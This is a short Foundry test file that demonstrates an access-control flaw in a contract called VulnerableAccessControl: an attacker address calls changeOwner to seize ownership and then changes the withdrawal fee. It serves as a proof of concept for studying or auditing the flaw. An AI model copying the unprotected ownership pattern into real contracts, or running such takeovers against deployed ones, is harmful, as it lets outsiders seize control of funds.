
 pragma solidity ^0.8.20;

 import "forge-std/Test.sol";
 import "../src/VulnerableAccessControl.sol";

 contract VulnerableAccessControlTest is Test {

     VulnerableAccessControl vault;

     address admin = address(0x1);
     address attacker = address(0x2);

     function setUp() public {
         vm.prank(admin);
         vault = new VulnerableAccessControl();
     }

     function test_UnauthorizedOwnershipTakeover() public {

         // Verify the original administrator
         assertEq(vault.owner(), admin);

         // An unauthorized attacker changes the owner
         vm.prank(attacker);
         vault.changeOwner(attacker);

         // The attacker becomes the new owner
         assertEq(vault.owner(), attacker);

         // The attacker can now modify a critical parameter
         vm.prank(attacker);
         vault.setWithdrawalFee(1000);

         // Verify the unauthorized modification
         assertEq(vault.withdrawalFeeBps(), 1000);
     }
 }
